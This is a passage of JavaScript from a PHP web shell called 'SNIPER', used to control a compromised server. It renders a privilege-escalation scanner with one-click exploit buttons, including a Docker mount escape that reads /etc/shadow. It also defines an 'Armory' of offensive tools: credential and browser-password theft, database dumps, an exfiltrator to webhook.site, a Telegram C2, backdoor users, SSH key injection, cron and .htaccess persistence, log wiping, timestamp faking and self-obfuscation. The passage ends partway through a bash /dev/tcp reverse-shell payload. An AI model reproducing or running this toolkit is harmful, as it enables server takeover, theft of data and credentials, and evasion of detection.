                if (btn) { btn.disabled = false; btn.innerHTML = '▶ Execute Exploit'; }
                if (!res) return;
                if (j.ok) {
                    res.innerHTML = '<div class="pv-cmd-label">Exploit Output</div>' +
                        '<div class="pv-cmd-text">' + pvEsc((j.output || '(no output — command may have opened an interactive shell that exited)').trim()) + '</div>' +
                        (j.cwd ? '<div style="font-size:.6rem;color:var(--muted);margin-top:4px;">cwd: ' + pvEsc(j.cwd) + '</div>' : '');
                } else {
                    res.innerHTML = '<span style="color:var(--primary);">✗ ERROR: ' + pvEsc(j.error || 'execution failed') + '</span>';
                }
            })
            .catch(e => {
                if (btn) { btn.disabled = false; btn.innerHTML = '▶ Execute Exploit'; }
                if (res) res.innerHTML = '<span style="color:var(--primary);">✗ Network error: ' + pvEsc(String(e)) + '</span>';
            });
        }

        function jsSelfDestruct() {
            if (!confirm('☠️ SELF DESTRUCT\n\nThis will PERMANENTLY DELETE the SNIPER shell file from the server:\n' + location.pathname + '\n\nThis action CANNOT be undone.\n\nDelete karna hai?')) return;
            if (!confirm('⚠️ FINAL WARNING\n\nThe shell will be gone forever after this.\n\nSure?')) return;
            const f = document.createElement('form');
            f.method = 'POST';
            f.innerHTML = '<input type="hidden" name="self_destruct" value="1">';
            document.body.appendChild(f);
            f.submit();
        }

        function pvCopy(btn) {
            const text = btn.parentElement.textContent.replace('Copy', '').trim();
            navigator.clipboard.writeText(text).then(() => {
                btn.textContent = '✓';
                setTimeout(() => btn.textContent = 'Copy', 1500);
            });
        }

        function pvToggleCron(id) {
            const el = document.getElementById(id);
            if (el) el.style.display = el.style.display === 'none' ? 'block' : 'none';
        }

        function renderPrivesc(d) {
            const out = document.getElementById('privescResults');
            let html = '';

            // USER & SYSTEM
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>📋 User & System Info</span><span class="pv-badge gray">info</span></div>';
            html += '<div class="pv-body"><div class="pv-info-box">';
            html += pvEsc(d.user.id) + '<br>Kernel: ' + pvEsc(d.user.kernel) + '<br>';
            html += 'Hostname: ' + pvEsc(d.user.hostname) + ' · PHP User: ' + pvEsc(d.user.php_user);
            html += '</div></div></div>';

            // SUID BINARIES
            const suidCount = (d.suid || []).length;
            const suidExploit = (d.suid || []).filter(s => s.gtfo).length;
            const suidBadge = suidExploit > 0 ? '<span class="pv-badge red">' + suidExploit + ' EXPLOITABLE</span>' : '<span class="pv-badge gray">' + suidCount + ' found</span>';
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>🔴 SUID Binaries</span>' + suidBadge + '</div>';
            html += '<div class="pv-body">';
            if (!suidCount) {
                html += '<div class="pv-empty">No SUID binaries found</div>';
            } else {
                (d.suid || []).forEach(s => {
                    const cls = s.gtfo ? 'danger' : 'ok';
                    const icon = s.gtfo ? 'fa-exclamation-triangle' : 'fa-check-circle';
                    const iconColor = s.gtfo ? 'var(--primary)' : 'var(--muted)';
                    const id = 'pvx_' + (pvSeq++);
                    if (s.gtfo) pvRegistry[id] = { path: s.path, cmd: s.exploit };
                    html += '<div class="pv-item ' + cls + '">';
                    html += '<i class="fas ' + icon + ' pv-icon" style="color:' + iconColor + ';"></i>';
                    html += '<span class="pv-path">' + pvEsc(s.path) + '</span>';
                    if (s.gtfo) {
                        html += '<button class="pv-exploit-btn" onclick="pvRevealExploit(\'' + id + '\')">⚡ Exploit</button>';
                        html += '<div class="pv-exploit-cmd" id="' + id + '"></div>';
                    } else {
                        html += '<span class="pv-info">standard system binary</span>';
                    }
                    html += '</div>';
                });
            }
            html += '</div></div>';

            // SGID BINARIES
            const sgidCount = (d.sgid || []).length;
            const sgidExploit = (d.sgid || []).filter(s => s.gtfo).length;
            const sgidBadge = sgidExploit > 0 ? '<span class="pv-badge yellow">' + sgidExploit + ' EXPLOITABLE</span>' : '<span class="pv-badge gray">' + sgidCount + ' found</span>';
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>🟡 SGID Binaries</span>' + sgidBadge + '</div>';
            html += '<div class="pv-body">';
            if (!sgidCount) {
                html += '<div class="pv-empty">No SGID binaries found</div>';
            } else {
                (d.sgid || []).forEach(s => {
                    const cls = s.gtfo ? 'warn' : 'ok';
                    const id = 'pvx_' + (pvSeq++);
                    if (s.gtfo) pvRegistry[id] = { path: s.path, cmd: s.exploit };
                    html += '<div class="pv-item ' + cls + '">';
                    html += '<i class="fas fa-exclamation-circle pv-icon" style="color:' + (s.gtfo ? 'var(--warning)' : 'var(--muted)') + ';"></i>';
                    html += '<span class="pv-path">' + pvEsc(s.path) + '</span>';
                    if (s.gtfo) {
                        html += '<button class="pv-exploit-btn" onclick="pvRevealExploit(\'' + id + '\')">⚡ Exploit</button>';
                        html += '<div class="pv-exploit-cmd" id="' + id + '"></div>';
                    } else {
                        html += '<span class="pv-info">standard</span>';
                    }
                    html += '</div>';
                });
            }
            html += '</div></div>';

            // SUDO RIGHTS
            const sudoHasNOPASSWD = typeof d.sudo === 'string' && d.sudo.indexOf('NOPASSWD') !== -1;
            const sudoBadge = sudoHasNOPASSWD ? '<span class="pv-badge red">NOPASSWD FOUND</span>' : '<span class="pv-badge gray">check</span>';
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>🔑 Sudo Rights</span>' + sudoBadge + '</div>';
            html += '<div class="pv-body">';
            if (sudoHasNOPASSWD) {
                html += '<div class="pv-warning-box"><i class="fas fa-unlock"></i> NOPASSWD entry detected — instant privilege escalation may be possible!</div>';
            }
            html += '<div class="pv-info-box">' + pvEsc(d.sudo) + '</div>';
            html += '</div></div>';

            // CRON JOBS
            const cronCount = (d.cron || []).length;
            const cronWritable = (d.cron || []).filter(c => c.writable).length;
            const cronBadge = cronWritable > 0 ? '<span class="pv-badge red">' + cronWritable + ' WRITABLE</span>' : '<span class="pv-badge gray">' + cronCount + ' found</span>';
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>📅 Cron Jobs</span>' + cronBadge + '</div>';
            html += '<div class="pv-body">';
            if (!cronCount) {
                html += '<div class="pv-empty">No readable cron jobs found (try Root Mode)</div>';
            } else {
                (d.cron || []).forEach((c, i) => {
                    const cls = c.writable ? 'danger' : 'ok';
                    const cid = 'pvcron_' + i;
                    html += '<div class="pv-item ' + cls + '">';
                    html += '<i class="fas ' + (c.writable ? 'fa-unlock' : 'fa-lock') + ' pv-icon" style="color:' + (c.writable ? 'var(--primary)' : 'var(--muted)') + ';"></i>';
                    html += '<span class="pv-path">' + pvEsc(c.path) + '</span>';
                    if (c.writable) {
                        html += '<span class="pv-info">⚠️ WRITABLE — modifying this cron can give root</span>';
                    }
                    html += '<button class="pv-toggle-btn" onclick="pvToggleCron(\'' + cid + '\')">View</button>';
                    html += '<div class="pv-cron-content" id="' + cid + '">' + pvEsc(c.content) + '</div>';
                    html += '</div>';
                });
            }
            html += '</div></div>';

            // SSH KEYS
            const sshCount = (d.ssh_keys || []).length;
            const sshBadge = sshCount > 0 ? '<span class="pv-badge yellow">' + sshCount + ' FOUND</span>' : '<span class="pv-badge gray">none</span>';
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>🔐 SSH Keys</span>' + sshBadge + '</div>';
            html += '<div class="pv-body">';
            if (!sshCount) {
                html += '<div class="pv-empty">No SSH keys found</div>';
            } else {
                (d.ssh_keys || []).forEach(k => {
                    const cls = k.readable ? 'warn' : 'ok';
                    html += '<div class="pv-item ' + cls + '">';
                    html += '<i class="fas fa-key pv-icon" style="color:var(--warning);"></i>';
                    html += '<span class="pv-path">' + pvEsc(k.path) + '</span>';
                    if (k.readable) {
                        html += '<button class="pv-toggle-btn" onclick="openFileViewer(\'' + pvEsc(k.path).replace(/'/g, "\\'") + '\')">Open</button>';
                    } else {
                        html += '<span class="pv-info">not readable (try Root Mode)</span>';
                    }
                    html += '</div>';
                });
            }
            html += '</div></div>';

            // WRITABLE CRITICAL PATHS
            const wcCount = (d.writable_critical || []).length;
            const wcBadge = wcCount > 0 ? '<span class="pv-badge red">' + wcCount + ' WRITABLE</span>' : '<span class="pv-badge green">SECURE</span>';
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>⚡ Writable Critical Paths</span>' + wcBadge + '</div>';
            html += '<div class="pv-body">';
            if (!wcCount) {
                html += '<div class="pv-empty" style="color:var(--success);">✓ No critical system paths are writable — good security</div>';
            } else {
                html += '<div class="pv-warning-box"><i class="fas fa-exclamation-triangle"></i> These paths are WRITABLE by the current user — potential privilege escalation vectors!</div>';
                (d.writable_critical || []).forEach(w => {
                    html += '<div class="pv-item danger">';
                    html += '<i class="fas fa-bolt pv-icon" style="color:var(--primary);"></i>';
                    html += '<span class="pv-path">' + pvEsc(w.path) + '</span>';
                    html += '<span class="pv-info" style="color:var(--primary);">' + pvEsc(w.danger) + '</span>';
                    html += '</div>';
                });
            }
            html += '</div></div>';

            // CAPABILITIES
            const capCount = (d.capabilities || []).length;
            const capDanger = (d.capabilities || []).filter(c => c.caps.indexOf('setuid') !== -1 || c.caps.indexOf('setgid') !== -1).length;
            const capBadge = capDanger > 0 ? '<span class="pv-badge red">' + capDanger + ' DANGEROUS</span>' : '<span class="pv-badge gray">' + capCount + ' found</span>';
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>🛡️ Linux Capabilities</span>' + capBadge + '</div>';
            html += '<div class="pv-body">';
            if (!capCount) {
                html += '<div class="pv-empty">No special capabilities found</div>';
            } else {
                (d.capabilities || []).forEach(c => {
                    const dangerous = c.caps.indexOf('setuid') !== -1 || c.caps.indexOf('setgid') !== -1;
                    const cls = dangerous ? 'danger' : 'ok';
                    html += '<div class="pv-item ' + cls + '">';
                    html += '<i class="fas fa-shield-alt pv-icon" style="color:' + (dangerous ? 'var(--primary)' : 'var(--muted)') + ';"></i>';
                    html += '<span class="pv-path">' + pvEsc(c.path) + '</span>';
                    html += '<span class="pv-info">' + pvEsc(c.caps) + '</span>';
                    if (dangerous) html += '<span class="pv-info" style="color:var(--primary);">can change UID/GID → root possible</span>';
                    html += '</div>';
                });
            }
            html += '</div></div>';

            // DOCKER
            const dockerExploit = d.docker && d.docker.socket && d.docker.group;
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>🐳 Docker</span>' + (dockerExploit ? '<span class="pv-badge red">EXPLOITABLE</span>' : '<span class="pv-badge gray">check</span>') + '</div>';
            html += '<div class="pv-body">';
            if (dockerExploit) {
                const did = 'pvx_' + (pvSeq++);
                pvRegistry[did] = { path: 'Docker socket + group membership', cmd: 'docker run -v /:/mnt --rm alpine chroot /mnt sh -c "id; cat /etc/shadow 2>/dev/null | head -3"' };
                html += '<div class="pv-warning-box"><i class="fab fa-docker"></i> Docker socket accessible AND user in docker group — INSTANT ROOT via container mount!</div>';
                html += '<div style="margin-top:6px;"><button class="pv-exploit-btn" onclick="pvRevealExploit(\'' + did + '\')">⚡ Exploit</button>';
                html += '<div class="pv-exploit-cmd" id="' + did + '"></div></div>';
            } else {
                html += '<div class="pv-info-box">Socket: ' + (d.docker.socket ? 'exists' : 'not found') + ' · In docker group: ' + (d.docker.group ? 'YES' : 'no') + '</div>';
            }
            html += '</div></div>';

            // KERNEL
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>🐧 Kernel Exploits</span><span class="pv-badge yellow">check version</span></div>';
            html += '<div class="pv-body">';
            html += '<div class="pv-info-box">Current: ' + pvEsc(d.kernel.version) + '</div>';
            (d.kernel.cves || []).forEach(k => {
                const diffColor = k.diff === 'Easy' ? 'var(--primary)' : (k.diff === 'Medium' ? 'var(--warning)' : 'var(--muted)');
                html += '<div class="pv-item warn">';
                html += '<i class="fas fa-bug pv-icon" style="color:var(--warning);"></i>';
                html += '<span class="pv-path">' + pvEsc(k.cve) + ' — ' + pvEsc(k.name) + '</span>';
                html += '<span class="pv-info">Affects: ' + pvEsc(k.affected) + ' · Difficulty: <span style="color:' + diffColor + ';">' + pvEsc(k.diff) + '</span></span>';
                html += '</div>';
            });
            html += '</div></div>';

            // CONFIG FILES
            const cfgCount = (d.config_files || []).length;
            const cfgBadge = cfgCount > 0 ? '<span class="pv-badge yellow">' + cfgCount + ' FOUND</span>' : '<span class="pv-badge gray">none</span>';
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>📄 Config Files (credentials)</span>' + cfgBadge + '</div>';
            html += '<div class="pv-body">';
            if (!cfgCount) {
                html += '<div class="pv-empty">No config files with potential credentials found</div>';
            } else {
                html += '<div class="pv-info-box" style="color:var(--warning);">These files may contain database passwords, API keys, or secrets.</div>';
                (d.config_files || []).forEach(c => {
                    const cls = c.readable ? 'warn' : 'ok';
                    html += '<div class="pv-item ' + cls + '">';
                    html += '<i class="fas fa-file-code pv-icon" style="color:var(--warning);"></i>';
                    html += '<span class="pv-path">' + pvEsc(c.path) + '</span>';
                    if (c.readable) {
                        html += '<button class="pv-toggle-btn" onclick="openFileViewer(\'' + pvEsc(c.path).replace(/'/g, "\\'") + '\')">Open</button>';
                    } else {
                        html += '<span class="pv-info">not readable</span>';
                    }
                    html += '</div>';
                });
            }
            html += '</div></div>';

            // HISTORY FILES
            const histCount = (d.history_files || []).length;
            const histBadge = histCount > 0 ? '<span class="pv-badge yellow">' + histCount + ' FOUND</span>' : '<span class="pv-badge gray">none</span>';
            html += '<div class="pv-section">';
            html += '<div class="pv-head"><span>📜 History Files</span>' + histBadge + '</div>';
            html += '<div class="pv-body">';
            if (!histCount) {
                html += '<div class="pv-empty">No history files found</div>';
            } else {
                (d.history_files || []).forEach(h => {
                    const cls = h.readable ? 'warn' : 'ok';
                    html += '<div class="pv-item ' + cls + '">';
                    html += '<i class="fas fa-history pv-icon" style="color:var(--warning);"></i>';
                    html += '<span class="pv-path">' + pvEsc(h.path) + '</span>';
                    if (h.readable) {
                        html += '<button class="pv-toggle-btn" onclick="openFileViewer(\'' + pvEsc(h.path).replace(/'/g, "\\'") + '\')">Open</button>';
                    } else {
                        html += '<span class="pv-info">not readable</span>';
                    }
                    html += '</div>';
                });
            }
            html += '</div></div>';

            // SUMMARY
            const totalFindings = suidExploit + sgidExploit + (sudoHasNOPASSWD ? 1 : 0) + cronWritable + wcCount + (dockerExploit ? 1 : 0) + capDanger;
            html += '<div style="text-align:center;padding:16px;margin-top:8px;">';
            html += '<div style="font-size:1.3rem;font-weight:700;color:' + (totalFindings > 0 ? 'var(--primary)' : 'var(--success)') + ';">';
            html += totalFindings > 0 ? '⚠️ ' + totalFindings + ' potential privesc vector(s) found' : '✓ No obvious privesc vectors found';
            html += '</div>';
            html += '<div style="font-size:.72rem;color:var(--muted);margin-top:6px;">Scan completed in read-only mode · Nothing was modified</div>';
            html += '</div>';

            out.innerHTML = html;
        }
        // ============================================
        // ARMORY — OFFENSIVE TOOLKIT (23 tools)
        // ============================================
        const ARMORY_CATS = {
            recon:    ['portscan', 'netrecon', 'pingsweep', 'credharvest', 'dbdetect', 'dbquery', 'sysloot', 'dbdump'],
            exploit:  ['privesc_exploit', 'browserdump', 'cloudcreds', 'cmstoolkit'],
            backdoor: ['revshell', 'bindshell', 'sshinject', 'adduser', 'mysqludf'],
            network:  ['socksrelay', 'httpreq', 'exfil', 'tgc2'],
            stealth:  ['logclean', 'stealth', 'obfuscate', 'touchfake'],
            persist:  ['cronbackdoor', 'htaccessbd']
        };
        const ARMORY_TOOLS = {
            portscan:       { name: 'Port Scanner', icon: 'fa-plug', desc: 'Scan ports on any host from this server (pure PHP, no nmap needed)', danger: false, btn: 'SCAN PORTS', fields: [
                                { k: 'host', t: 'text', l: 'Target host / IP', v: '127.0.0.1' },
                                { k: 'ports', t: 'text', l: 'Custom ports (blank = top 50)', v: '', ph: 'e.g. 80,443,8000-8100' } ] },
            netrecon:       { name: 'Network Recon', icon: 'fa-network-wired', desc: 'ARP table, routes, DNS, listeners, public IP, firewall rules', danger: false, btn: 'RUN RECON', fields: [] },
            pingsweep:      { name: 'Ping Sweep', icon: 'fa-broadcast-tower', desc: 'Discover live hosts on a /24 subnet (nmap or parallel ping)', danger: false, btn: 'SWEEP', fields: [
                                { k: 'subnet', t: 'text', l: 'Subnet (first 3 octets)', v: '', ph: '192.168.1' } ] },
            credharvest:    { name: 'Cred Harvester', icon: 'fa-key', desc: 'Auto-find config/credential files + regex-extract passwords & API keys', danger: false, btn: 'HARVEST', fields: [
                                { k: 'path', t: 'text', l: 'Start path (blank = shell dir)', v: '', ph: '/var/www' } ] },
            dbdetect:       { name: 'DB Detector', icon: 'fa-database', desc: 'Detect MySQL/Postgres/Mongo/Redis + config creds + default login attempts', danger: false, btn: 'DETECT', fields: [] },
            dbquery:        { name: 'DB Query Box', icon: 'fa-terminal', desc: 'Direct SQL query box against MySQL (creds from detector or configs)', danger: false, btn: 'EXECUTE SQL', fields: [
                                { k: 'host', t: 'text', l: 'Host', v: 'localhost' },
                                { k: 'user', t: 'text', l: 'User', v: 'root' },
                                { k: 'pass', t: 'password', l: 'Password', v: '' },
                                { k: 'db', t: 'text', l: 'Database', v: '' },
                                { k: 'query', t: 'textarea', l: 'SQL query', v: 'SELECT user, host FROM mysql.user;' } ] },
            sysloot:        { name: 'System Files Loot', icon: 'fa-folder-open', desc: 'View + download important system files — passwd, shadow, sudoers, SSH keys, histories, server configs', danger: false, btn: 'SCAN SYSTEM', fields: [] },
            dbdump:         { name: 'DB Full Dump', icon: 'fa-box-open', desc: 'One-click full database dump (mysqldump/pg_dump) — download SQL file directly', danger: true, btn: 'DUMP DATABASE', fields: [
                                { k: 'dbtype', t: 'select', l: 'Type', v: 'mysql', opts: [['mysql', 'MySQL / MariaDB'], ['postgres', 'PostgreSQL']] },
                                { k: 'host', t: 'text', l: 'Host', v: 'localhost' },
                                { k: 'user', t: 'text', l: 'User', v: 'root' },
                                { k: 'pass', t: 'password', l: 'Password', v: '' },
                                { k: 'db', t: 'text', l: 'Database (blank = all)', v: '' } ] },
            mysqludf:       { name: 'MySQL UDF Backdoor', icon: 'fa-bolt', desc: 'sys_exec() UDF function — persistent RCE from SQL queries (MySQL root / FILE priv / root mode)', danger: true, btn: 'GO', fields: [
                                { k: 'action', t: 'select', l: 'Action', v: 'recon', opts: [['recon', 'Recon only (safe)'], ['install', 'Install backdoor']] },
                                { k: 'host', t: 'text', l: 'Host', v: 'localhost' },
                                { k: 'user', t: 'text', l: 'User', v: 'root' },
                                { k: 'pass', t: 'password', l: 'Password', v: '' },
                                { k: 'arch', t: 'select', l: 'Architecture', v: '64', opts: [['64', 'x86_64 (most common)'], ['32', 'x86 (32-bit)']] } ] },
            tgc2:           { name: 'Telegram C2', icon: 'fa-paper-plane', desc: 'Bot token do — data + loot files Telegram pe bhejo, SQL database browse + auto RCE check, background bot /exec commands leta hai', danger: false, btn: 'OPEN PANEL', fields: [] },
            privesc_exploit:{ name: 'Privesc Exploiter', icon: 'fa-microchip', desc: 'Kernel-based exploit suggester (PwnKit / DirtyPipe / DirtyCow) — asks confirmation before executing', danger: true, btn: 'GO', fields: [
                                { k: 'mode', t: 'select', l: 'Mode', v: 'suggest', opts: [['suggest', 'Suggest exploits'], ['run', 'Run command']] },
                                { k: 'cmd', t: 'textarea', l: 'Exploit command (run mode)', v: '' } ] },
            browserdump:    { name: 'Browser Loot', icon: 'fa-fingerprint', desc: 'Locate + copy Firefox/Chrome credential stores (root mode = all users)', danger: false, btn: 'GRAB', fields: [] },
            cloudcreds:     { name: 'Cloud Creds', icon: 'fa-cloud', desc: 'AWS/GCP/Azure env vars, cred files, k8s tokens, metadata endpoints', danger: false, btn: 'GRAB', fields: [] },
            cmstoolkit:     { name: 'CMS Toolkit', icon: 'fa-wordpress', desc: 'Find WP/Joomla/Drupal/Laravel configs → parse DB creds → dump user tables', danger: false, btn: 'GO', fields: [
                                { k: 'action', t: 'select', l: 'Action', v: 'find', opts: [['find', 'Find configs'], ['dump', 'Dump users']] },
                                { k: 'path', t: 'text', l: 'Config path (dump mode)', v: '', ph: '/var/www/html/wp-config.php' } ] },
            revshell:       { name: 'Rev Shell Gen', icon: 'fa-exchange-alt', desc: 'One-click reverse shell payloads (bash/php/python/nc/perl/ruby/powershell) + listener cmd', danger: false, btn: 'GENERATE', fields: [
                                { k: 'host', t: 'text', l: 'Your IP (LHOST)', v: '' },
                                { k: 'port', t: 'text', l: 'Your port (LPORT)', v: '4444' } ] },
            bindshell:      { name: 'Bind Shell', icon: 'fa-server', desc: 'Spawn background shell listener on this server — connect with nc', danger: true, btn: 'SPAWN', fields: [
                                { k: 'port', t: 'text', l: 'Listen port', v: '4444' } ] },
            sshinject:      { name: 'SSH Key Injector', icon: 'fa-user-secret', desc: 'Append your public key to authorized_keys (current user / root / other) — persistent SSH access', danger: true, btn: 'INJECT', fields: [
                                { k: 'pubkey', t: 'textarea', l: 'Public key', v: '', ph: 'ssh-ed25519 AAAA... you@box' },
                                { k: 'user', t: 'text', l: 'Target user (blank = current, root = root)', v: '' } ] },
            adduser:        { name: 'New User Creator', icon: 'fa-user-plus', desc: 'Create backdoor OS account with password (+ optional sudo NOPASSWD) — needs ROOT MODE', danger: true, btn: 'CREATE USER', fields: [
                                { k: 'username', t: 'text', l: 'Username', v: '', ph: 'svc_backup' },
                                { k: 'password', t: 'text', l: 'Password', v: '' },
                                { k: 'sudo', t: 'checkbox', l: 'Grant sudo NOPASSWD', v: false } ] },
            socksrelay:     { name: 'TCP Relay / Pivot', icon: 'fa-random', desc: 'Relay a local port to an internal host:port (socat/ncat) — internal network pivot', danger: true, btn: 'START RELAY', fields: [
                                { k: 'listen_port', t: 'text', l: 'Listen port', v: '1080' },
                                { k: 'target_host', t: 'text', l: 'Target host', v: '', ph: '10.10.10.5' },
                                { k: 'target_port', t: 'text', l: 'Target port', v: '80' } ] },
            httpreq:        { name: 'HTTP Request', icon: 'fa-globe', desc: 'Make arbitrary HTTP requests from this server (SSRF / internal pivot / metadata)', danger: false, btn: 'SEND', fields: [
                                { k: 'url', t: 'text', l: 'URL', v: '', ph: 'http://169.254.169.254/latest/meta-data/' },
                                { k: 'method', t: 'select', l: 'Method', v: 'GET', opts: [['GET','GET'],['POST','POST'],['PUT','PUT'],['DELETE','DELETE'],['HEAD','HEAD'],['OPTIONS','OPTIONS'],['PATCH','PATCH']] },
                                { k: 'headers', t: 'textarea', l: 'Headers (one per line)', v: '' },
                                { k: 'body', t: 'textarea', l: 'Body (POST/PUT)', v: '' } ] },
            exfil:          { name: 'Data Exfiltrator', icon: 'fa-cloud-upload-alt', desc: 'Zip a file/folder and upload to your receiver (webhook.site etc.) — max 50MB', danger: true, btn: 'EXFILTRATE', fields: [
                                { k: 'path', t: 'text', l: 'Path to exfiltrate', v: '', ph: '/var/www/html/wp-config.php' },
                                { k: 'url', t: 'text', l: 'Receiver URL', v: '', ph: 'https://webhook.site/xxxx' } ] },
            logclean:       { name: 'Log Cleaner', icon: 'fa-broom', desc: 'Wipe your IP/user traces from auth/access/syslog + bash history (optional backup)', danger: true, btn: 'CLEAN', fields: [
                                { k: 'ip', t: 'text', l: 'Your IP', v: '' },
                                { k: 'user', t: 'text', l: 'Username to wipe', v: '' },
                                { k: 'backup', t: 'checkbox', l: 'Backup logs first (.sniperbak)', v: true } ] },
            stealth:        { name: 'Stealth Mode', icon: 'fa-eye-slash', desc: 'Fake Apache 404 page for unauthenticated visitors — login page sirf ?sniper=1 laga ke dikhega', danger: false, btn: 'APPLY', fields: [
                                { k: 'enable', t: 'select', l: 'Mode', v: '1', opts: [['1', 'ENABLE stealth'], ['0', 'DISABLE stealth']] } ] },
            obfuscate:      { name: 'Self Obfuscator', icon: 'fa-file-code', desc: 'Create gzip+base64 encoded copy of this shell — invisible to casual grep/source review', danger: false, btn: 'OBFUSCATE', fields: [] },
            touchfake:      { name: 'Timestamp Faker', icon: 'fa-clock', desc: 'Fake file mtime — copy from reference file or set custom date (anti-forensic)', danger: true, btn: 'FAKE IT', fields: [
                                { k: 'target', t: 'text', l: 'Target file', v: '' },
                                { k: 'ref', t: 'text', l: 'Reference file (copy mtime)', v: '', ph: '/etc/passwd' },
                                { k: 'date', t: 'text', l: 'OR date YYYYMMDDhhmm.ss', v: '', ph: '202301010900.00' } ] },
            cronbackdoor:   { name: 'Cron Backdoor', icon: 'fa-calendar', desc: 'Scheduled persistence — re-drop this shell or run any command on cron (survives reboot)', danger: true, btn: 'INSTALL', fields: [
                                { k: 'schedule', t: 'text', l: 'Cron schedule', v: '*/5 * * * *' },
                                { k: 'command', t: 'textarea', l: 'Command (blank = re-drop this shell)', v: '' },
                                { k: 'root', t: 'checkbox', l: 'Install in ROOT crontab', v: false } ] },
            htaccessbd:     { name: '.htaccess Backdoor', icon: 'fa-file-signature', desc: 'Apache persistence — shell disguised as .css/.js asset via .htaccess SetHandler', danger: true, btn: 'INSTALL', fields: [
                                { k: 'dir', t: 'text', l: 'Web directory (blank = shell dir)', v: '' },
                                { k: 'ext', t: 'text', l: 'Disguise extension', v: 'css' } ] }
        };
        let armCurCat = 'recon';

        function jsArmory() {
            document.getElementById('armoryModal').style.display = 'flex';
            armRenderCat(armCurCat);
        }
        function jsArmoryClose() {
            document.getElementById('armoryModal').style.display = 'none';
        }
        function armEsc(s) {
            return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
        }
        function armRenderCat(cat) {
            armCurCat = cat;
            document.querySelectorAll('.arm-cat').forEach(function (b) { b.classList.toggle('arm-cat-active', b.dataset.cat === cat); });
            const grid = document.getElementById('armToolGrid');
            let html = '';
            ARMORY_CATS[cat].forEach(function (id) {
                const t = ARMORY_TOOLS[id];
                if (!t) return;
                html += '<div class="arm-card" onclick="armOpenTool(\'' + id + '\')">' +
                    '<div class="arm-card-ic"><i class="fas ' + t.icon + '"></i></div>' +
                    '<div class="arm-card-name">' + armEsc(t.name) + (t.danger ? ' <span class="arm-danger-chip">CONFIRM</span>' : '') + '</div>' +
                    '<div class="arm-card-desc">' + armEsc(t.desc) + '</div></div>';
            });
            grid.innerHTML = html;
            document.getElementById('armToolsWrap').style.display = 'block';
            document.getElementById('armToolDetail').style.display = 'none';
        }
        function armOpenTool(id) {
            const t = ARMORY_TOOLS[id];
            if (!t) return;
            if (id === 'tgc2') { armOpenTg(); return; }
            let f = '';
            (t.fields || []).forEach(function (fd) {
                if (fd.t === 'select') {
                    let opts = '';
                    fd.opts.forEach(function (o) { opts += '<option value="' + armEsc(o[0]) + '"' + (fd.v === o[0] ? ' selected' : '') + '>' + armEsc(o[1]) + '</option>'; });
                    f += '<label class="arm-field"><span>' + armEsc(fd.l) + '</span><select data-k="' + armEsc(fd.k) + '">' + opts + '</select></label>';
                } else if (fd.t === 'textarea') {
                    f += '<label class="arm-field arm-field-full"><span>' + armEsc(fd.l) + '</span><textarea data-k="' + armEsc(fd.k) + '" rows="3" placeholder="' + armEsc(fd.ph || '') + '">' + armEsc(fd.v || '') + '</textarea></label>';
                } else if (fd.t === 'checkbox') {
                    f += '<label class="arm-check"><input type="checkbox" data-k="' + armEsc(fd.k) + '" data-t="cb"' + (fd.v ? ' checked' : '') + '> ' + armEsc(fd.l) + '</label>';
                } else {
                    f += '<label class="arm-field"><span>' + armEsc(fd.l) + '</span><input type="' + armEsc(fd.t) + '" data-k="' + armEsc(fd.k) + '" value="' + armEsc(fd.v || '') + '" placeholder="' + armEsc(fd.ph || '') + '"></label>';
                }
            });
            document.getElementById('armToolFormTitle').innerHTML = '<i class="fas ' + t.icon + '"></i> ' + armEsc(t.name);
            document.getElementById('armToolDesc').textContent = t.desc;
            document.getElementById('armToolForm').innerHTML = f;
            const runBtn = document.getElementById('armRunBtn');
            runBtn.style.display = '';
            runBtn.textContent = t.btn || 'RUN';
            runBtn.onclick = function () { armRunTool(id, false); };
            document.getElementById('armConfirmBox').style.display = 'none';
            document.getElementById('armOutput').textContent = '// output will appear here';
            document.getElementById('armToolsWrap').style.display = 'none';
            document.getElementById('armToolDetail').style.display = 'block';
        }
        function armCollectParams() {
            const params = {};
            document.querySelectorAll('#armToolForm [data-k]').forEach(function (el) {
                params[el.dataset.k] = el.dataset.t === 'cb' ? (el.checked ? '1' : '') : el.value;
            });
            return params;
        }
        function armRunTool(id, confirmed) {
            const t = ARMORY_TOOLS[id];
            if (!t) return;
            const out = document.getElementById('armOutput');
            document.getElementById('armConfirmBox').style.display = 'none';
            if (id === 'revshell') { armGenRevshell(); return; }
            if (id === 'sysloot') { armRunSysloot(); return; }
            out.textContent = '[] running ' + t.name + ' ...';
            const payload = { tool: id, params: armCollectParams(), confirm: !!confirmed };
            fetch('?ajax=armory', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            }).then(function (r) { return r.json(); }).then(function (d) {
                if (d.confirm_required) {
                    let det = '';
                    Object.keys(d.details).forEach(function (k) {
                        det += '<div><span class="arm-det-k">' + armEsc(k) + ':</span> ' + armEsc(String(d.details[k])) + '</div>';
                    });
                    document.getElementById('armConfirmDetails').innerHTML = det;
                    document.getElementById('armConfirmGo').onclick = function () { armRunTool(id, true); };
                    document.getElementById('armConfirmBox').style.display = 'block';
                    out.textContent = '!! confirmation required — review details above, then press CONFIRM & EXECUTE';
                    return;
                }
                if (!d.ok) { out.textContent = 'X ERROR: ' + d.error; return; }
                out.textContent = d.data;
                if (d.files && d.files.length) { armRenderFiles(d.files, false, d.data); }
                if (d.suggestions) {
                    const first = Object.values(d.suggestions).find(function (v) { return v && v.length > 0; });
                    const cmdEl = document.querySelector('#armToolForm [data-k="cmd"]');
                    if (cmdEl && first) cmdEl.value = first;
                }
            }).catch(function (e) { out.textContent = 'X request failed: ' + e; });
        }
        function armGenRevshell() {
            const p = armCollectParams();
            const ip = p.host || 'YOUR_IP';
            const port = p.port || '4444';
            const payloads = [
                ['bash',     'bash -i >& /dev/tcp/' + ip + '/' + port + ' 0>&1'],
